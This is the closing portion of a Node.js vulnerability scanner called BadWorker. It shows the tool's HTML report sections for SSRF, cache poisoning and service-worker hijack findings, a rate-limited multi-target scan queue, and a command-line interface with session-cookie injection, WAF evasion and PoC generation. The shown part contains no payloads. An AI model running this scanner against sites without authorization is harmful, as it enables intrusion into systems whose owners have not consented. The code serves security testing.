${r.cache_poison_confirmed.length > 0 ? `
<h2 style="color:#22d3ee">🗄️ Cache Poisoning Confirmado</h2>
${mkTable(['Severity','Cache','URL','Prova'], cacheRows)}` : ''}

${r.worker_crashes.length > 0 ? `
<h2 style="color:#eab308">💥 Worker Crashes (exceções reais)</h2>
${mkTable(['Severity','Worker','Payloads (mesmo erro)','Erro'], crashRows)}` : ''}

${r.shared_worker_crashes.length > 0 ? `
<h2 style="color:#eab308">💥 SharedWorker Crashes</h2>
${mkTable(['Severity','SharedWorker','Payloads (mesmo erro)','Erro'], swCrashRows)}` : ''}

${r.shared_worker_echo.length > 0 ? `
<h2 style="color:#818cf8">🔁 SharedWorker Echo Confirmado</h2>
${mkTable(['Severity','SharedWorker','Payload','Prova'], swEchoRows)}` : ''}

${r.ssrf_confirmed.length > 0 ? `
<h2 style="color:#ef4444">🌐 SSRF Confirmado (fetch/XHR com payload controlável)</h2>
${mkTable(['Severity','Method','URL','Canary','API','Prova'], ssrfRows)}` : ''}

${r.sw_fetch_hijack_confirmed.length > 0 ? `
<h2 style="color:#f43f5e">🕷️ Service Worker Fetch Hijacking Confirmado</h2>
${mkTable(['Severity','Comando','SW URL','Tipo de Prova','Detalhe'], swHijackRows)}` : ''}

${r.worker_url_injection_confirmed.length > 0 ? `
<h2 style="color:#fb923c">🎯 Worker URL Injection Confirmado (RSI via CDP)</h2>
${mkTable(['Severity','URL Capturada (CDP)','Canary Domain','Prova'], rsiRows)}` : ''}

${r.secret_findings.length > 0 ? `
<h2 style="color:#fcd34d">🔑 Secrets Hardcoded</h2>
${mkTable(['Severity','Tipo','Serviço','Valor (mascarado)','Localização'], secretRows)}` : ''}

${r.poc_files.length > 0 ? `
<h2 style="color:#a78bfa">💣 PoC Files</h2>
${mkTable(['Severity','ID','Finding','Arquivo'], pocRows)}` : ''}

${totalConfirmed === 0 && r.worker_crashes.length === 0 && r.shared_worker_crashes.length === 0 && r.secret_findings.length === 0 && r.sw_fetch_hijack_confirmed.length === 0 && r.worker_url_injection_confirmed.length === 0 ? `
<div style="background:#052e16;border:1px solid #166534;border-radius:8px;padding:20px;text-align:center;margin-top:20px">
  <div style="font-size:2rem;margin-bottom:8px">✅</div>
  <div style="color:#86efac;font-weight:600">Nenhum finding confirmado em runtime.</div>
  <div style="color:#64748b;font-size:.82rem;margin-top:6px">Workers detectados: ${r.workers.active.length} | Fuzzing executado com assinatura única</div>
</div>` : ''}

<div class="footer">BadWorker Runtime-Confirmed Edition v5.0.0 – FOR AUTHORIZED SECURITY TESTING ONLY – ${r.scan_metadata.end_time}</div>
</body>
</html>`;
  }

  // ============================================================================
  // SCAN (entry point)
  // ============================================================================
  async scan() {
    try {
      await this.phase1_detection();
      this.calculateSecurityScore();
      await this.phase4_reporting();
    } catch (err) {
      this._log(`Erro fatal: ${err.message}`, 'red', `${icons.cross} `);
      if (process.env.BW_DEBUG) console.error(err);
    }
  }
}

// ============================================================================
// MULTI-TARGET ORCHESTRATOR (mantido intacto — não muda a lógica de scan)
// ============================================================================
class BadWorkerQueue {
  constructor(targets, options = {}) {
    this.targets     = [...new Set(targets.map(t => t.trim()).filter(Boolean))];
    this.options     = options;
    this.concurrency = options.concurrency || 2;
    this.rateLimit   = options.rateLimit   || 10;
    this.delay       = options.delay       || 1500;
    this.maxRetries  = options.maxRetries  || 2;
    this.baseDir     = options.outputDir   || './bad-worker-results';
    this.queue       = [];
    this.running     = 0;
    this.done        = 0;
    this.failed      = 0;
    this.domainTimestamps = new Map();
    this.stateFile   = join(this.baseDir, '.queue-state.json');
  }

  _baseDomain(url) {
    try { const h = new URL(url).hostname; const p = h.split('.'); return p.length > 2 ? p.slice(-2).join('.') : h; }
    catch { return url; }
  }

  _slugify(url) {
    try { const u = new URL(url); return (u.hostname + u.pathname).replace(/[^a-zA-Z0-9_\-]/g,'_').replace(/__+/g,'_').substring(0,80); }
    catch { return url.replace(/[^a-zA-Z0-9]/g,'_').substring(0,80); }
  }

  _sleep(ms) { return new Promise(r => setTimeout(r, ms)); }

  async _waitForRateLimit(url) {
    const domain = this._baseDomain(url);
    const now    = () => Date.now();
    const window = 60_000;
    while (true) {
      const ts = (this.domainTimestamps.get(domain) || []).filter(t => now() - t < window);
      this.domainTimestamps.set(domain, ts);
      if (ts.length < this.rateLimit) { ts.push(now()); this.domainTimestamps.set(domain, ts); return; }
      await this._sleep(window - (now() - ts[0]) + 100);
    }
  }

  _saveState() {
    try {
      mkdirSync(this.baseDir, { recursive: true });
      writeFileSync(this.stateFile, JSON.stringify(
        this.queue.map(({ url, status, retries, error, startedAt, finishedAt }) =>
          ({ url, status, retries, error, startedAt, finishedAt })),
        null, 2
      ));
    } catch { /* silencia */ }
  }

  _loadState() {
    try { return existsSync(this.stateFile) ? JSON.parse(readFileSync(this.stateFile, 'utf8')) : null; }
    catch { return null; }
  }

  _printProgress(label = '') {
    const total = this.queue.length;
    const done  = this.done + this.failed;
    const pct   = total > 0 ? Math.round(done / total * 100) : 0;
    const bar   = '█'.repeat(Math.round(pct/2)) + '░'.repeat(50 - Math.round(pct/2));
    process.stdout.write(`\r${colors.cyan}[${done}/${total}]${colors.reset} [${bar}] ${pct}% ${colors.green}✓${this.done}${colors.reset} ${colors.red}✗${this.failed}${colors.reset} ${colors.yellow}⏳${this.running}${colors.reset}${label ? '  '+colors.dim+label.substring(0,40)+colors.reset : ''}`);
    if (done === total) process.stdout.write('\n');
  }

  async _runOne(entry) {
    const targetDir = join(this.baseDir, this._slugify(entry.url));
    entry.status = 'running'; entry.startedAt = new Date().toISOString();
    this._saveState();

    for (let attempt = 0; attempt <= this.maxRetries; attempt++) {
      if (attempt > 0) {
        await this._sleep(Math.min(2 ** attempt * 2000, 30_000));
        log(`Retry ${attempt}/${this.maxRetries}: ${entry.url}`, 'yellow', `${icons.warning} `);
      }
      try {
        const scanner = new BadWorker(entry.url, { ...this.options, outputDir: targetDir });
        await scanner.scan();
        entry.status = 'done'; entry.finishedAt = new Date().toISOString();
        entry.result = scanner.results; entry.outputDir = targetDir;
        this.done++; this._saveState(); return entry;
      } catch (err) {
        entry.retries = attempt + 1;
        if (attempt === this.maxRetries) {
          entry.status = 'failed'; entry.error = err.message;
          entry.finishedAt = new Date().toISOString();
          this.failed++; this._saveState();
          log(`Falha: ${entry.url} — ${err.message}`, 'red', `${icons.cross} `);
          return entry;
        }
      }
    }
  }

  async run() {
    mkdirSync(this.baseDir, { recursive: true });
    const saved = this.options.resume ? this._loadState() : null;
    this.queue = this.targets.map(url => {
      if (saved) {
        const s = saved.find(e => e.url === url);
        if (s && (s.status === 'done' || s.status === 'failed')) {
          if (s.status === 'done')   this.done++;
          if (s.status === 'failed') this.failed++;
          return { ...s, skipped: true };
        }
      }
      return { url, status: 'queued', retries: 0, result: null, error: null };
    });

    const pending = this.queue.filter(e => !e.skipped);
    log(`Fila: ${pending.length} alvo(s) | concorrência=${this.concurrency} | rate=${this.rateLimit}/min`, 'bright', `${icons.rocket} `);

    const semaphore = async fn => {
      while (this.running >= this.concurrency) await this._sleep(200);
      this.running++;
      try { return await fn(); } finally { this.running--; }
    };

    await Promise.all(pending.map((entry, idx) => async () => {
      if (idx > 0) await this._sleep(idx * this.delay);
      await this._waitForRateLimit(entry.url);
      this._printProgress(`scanning ${entry.url}`);
      const result = await semaphore(() => this._runOne(entry));
      this._printProgress(result.status === 'done' ? `✓ ${entry.url}` : `✗ ${entry.url}`);
      return result;
    }).map(t => t()));

    console.log('');
    await this._generateSummary();
  }

  async _generateSummary() {
    const completed = this.queue.filter(e => e.status === 'done' && e.result);
    const failed    = this.queue.filter(e => e.status === 'failed');

    const agg = { total: this.queue.length, done: completed.length, failed: failed.length,
                  dom_xss: 0, proto: 0, bc_echo: 0, cache: 0, ssrf: 0, sw_hijack: 0,
                  crashes: 0, sw_crashes: 0, sw_echo: 0,
                  secrets: 0, pocs: 0, highest_risk: 'LOW' };

    const targetSummaries = this.queue.map(e => {
      if (!e.result) return { url: e.url, status: e.status, error: e.error };
      const r = e.result;
      agg.dom_xss   += r.dom_xss_confirmed?.length     || 0;
      agg.proto     += r.proto_pollution?.length        || 0;
      agg.bc_echo   += r.bc_echo_confirmed?.length      || 0;
      agg.cache     += r.cache_poison_confirmed?.length || 0;
      agg.ssrf      += r.ssrf_confirmed?.length         || 0;
      agg.sw_hijack += r.sw_fetch_hijack_confirmed?.length || 0;
      agg.crashes   += r.worker_crashes?.length         || 0;
      agg.sw_crashes += r.shared_worker_crashes?.length || 0;
      agg.sw_echo   += r.shared_worker_echo?.length     || 0;
      agg.secrets   += r.secret_findings?.length        || 0;
      agg.pocs      += r.poc_files?.length              || 0;
      if (r.risk_level === 'HIGH') agg.highest_risk = 'HIGH';
      else if (r.risk_level === 'MEDIUM' && agg.highest_risk !== 'HIGH') agg.highest_risk = 'MEDIUM';
      return {
        url: e.url, status: e.status, risk: r.risk_level, score: r.security_score,
        dom_xss: r.dom_xss_confirmed?.length,    proto: r.proto_pollution?.length,
        bc_echo: r.bc_echo_confirmed?.length,    cache: r.cache_poison_confirmed?.length,
        ssrf: r.ssrf_confirmed?.length,          sw_echo: r.shared_worker_echo?.length,
        crashes: r.worker_crashes?.length,       sw_crashes: r.shared_worker_crashes?.length,
        secrets: r.secret_findings?.length,      pocs: r.poc_files?.length,
        report: join(e.outputDir, 'report.html'),
      };
    });

    const summary = { generated_at: new Date().toISOString(), aggregate: agg, targets: targetSummaries };
    const sp = join(this.baseDir, 'summary.json');
    writeFileSync(sp, JSON.stringify(summary, null, 2));
    log(`Summary: ${sp}`, 'green', `${icons.check} `);

    console.log('');
    log(`Concluído: ${agg.done} ok  ${agg.failed} falha`, 'bright', `  ${icons.stats} `);
    log(`DOM XSS: ${agg.dom_xss}  ProtoPollu: ${agg.proto}  BC Echo: ${agg.bc_echo}  Cache: ${agg.cache}  SSRF: ${agg.ssrf}  SW Hijack: ${agg.sw_hijack}`, agg.dom_xss > 0 || agg.ssrf > 0 || agg.sw_hijack > 0 ? 'red' : 'cyan', `  ${icons.bullet} `);
    log(`SW Echo: ${agg.sw_echo}  Crashes: ${agg.crashes + agg.sw_crashes}  Secrets: ${agg.secrets}  PoCs: ${agg.pocs}  Risk: ${agg.highest_risk}`, agg.highest_risk === 'HIGH' ? 'red' : 'yellow', `  ${icons.bullet} `);
    console.log('');
  }
}

// ============================================================================
// ENTRY POINT
// ============================================================================
const rawArgs   = process.argv.slice(2);
const getArg    = name => {
  const eq = rawArgs.find(a => a.startsWith(`--${name}=`));
  if (eq) return eq.split('=').slice(1).join('=');
  const idx = rawArgs.indexOf(`--${name}`);
  return idx !== -1 && rawArgs[idx+1] && !rawArgs[idx+1].startsWith('--') ? rawArgs[idx+1] : null;
};
const getArgInt = (name, def) => { const v = parseInt(getArg(name), 10); return isNaN(v) ? def : v; };

const inlineTargets = rawArgs.filter(a => !a.startsWith('--'));
let allTargets = [...inlineTargets];

const targetsFile = getArg('targets');
if (targetsFile) {
  try {
    const lines = readFileSync(targetsFile, 'utf8').split('\n').map(l=>l.trim()).filter(l=>l&&!l.startsWith('#'));
    allTargets = [...allTargets, ...lines];
    log(`Targets file: ${lines.length} URL(s) de "${targetsFile}"`, 'cyan', `${icons.file} `);
  } catch (e) {
    log(`Erro ao ler targets file: ${e.message}`, 'red', `${icons.cross} `);
    process.exit(1);
  }
}

if (allTargets.length === 0) {
  banner();
  console.log('Uso:\n');
  console.log('  node bad-worker-v5.0.js <url> [opções]');
  console.log('  node bad-worker-v5.0.js --targets=urls.txt [opções]\n');
  console.log('Opções:');
  console.log('  --no-headless        Exibir browser');
  console.log('  --no-html            Não gerar HTML');
  console.log('  --no-poc             Não gerar PoC files');
  console.log('  --no-secrets         Desativar secret scanner');
  console.log('  --no-stealth         Desativar WAF evasion');
  console.log('  --wait=<ms>          Tempo de espera após carregamento (padrão: 5000)');
  console.log('  --timeout=<ms>       Timeout de navegação (padrão: 30000)');
  console.log('  --output-dir=<dir>   Diretório de saída (padrão: ./bad-worker-results)');
  console.log('  --concurrency=<n>    Browsers simultâneos em multi-target (padrão: 2)');
  console.log('  --rate-limit=<n>     Max scans/min por domínio (padrão: 10)');
  console.log('  --delay=<ms>         Delay entre scans (padrão: 1500)');
  console.log('  --max-retries=<n>    Tentativas por alvo (padrão: 2)');
  console.log('  --resume             Retomar fila anterior');
  console.log('  --cookies=<path>     JSON com array de cookies');
  console.log('  --localstorage=<p>   JSON com objeto key:value');
  console.log('  --auth-header=<v>    Ex: "Bearer eyJ..."');
  console.log('\n  BW_DEBUG=1 para stack traces completos');
  process.exit(0);
}

banner();

const sessionOpts = {};
const cookiesArg  = getArg('cookies');
if (cookiesArg) { try { sessionOpts.cookies = JSON.parse(cookiesArg); } catch { sessionOpts.cookies = cookiesArg; } }
const lsArg = getArg('localstorage');
if (lsArg)    { try { sessionOpts.localStorageData = JSON.parse(lsArg); } catch { sessionOpts.localStorageData = lsArg; } }
const authHeader = getArg('auth-header');
if (authHeader) sessionOpts.authHeader = authHeader;

const options = {
  headless:    !rawArgs.includes('--no-headless'),
  htmlReport:  !rawArgs.includes('--no-html'),
  generatePoc: !rawArgs.includes('--no-poc'),
  scanSecrets: !rawArgs.includes('--no-secrets'),
  stealth:     !rawArgs.includes('--no-stealth'),
  waitTime:    getArgInt('wait', 5000),
  timeout:     getArgInt('timeout', 30000),
  outputDir:   getArg('output-dir') || './bad-worker-results',
  concurrency: getArgInt('concurrency', 2),
  rateLimit:   getArgInt('rate-limit', 10),
  delay:       getArgInt('delay', 1500),
  maxRetries:  getArgInt('max-retries', 2),
  resume:      rawArgs.includes('--resume'),
  ...sessionOpts,
};

if (allTargets.length === 1) {
  const scanner = new BadWorker(allTargets[0], options);
  await scanner.scan();
} else {
  log(`Multi-target: ${allTargets.length} alvo(s)`, 'bright', `${icons.target} `);
  const queue = new BadWorkerQueue(allTargets, options);
  await queue.run();
}
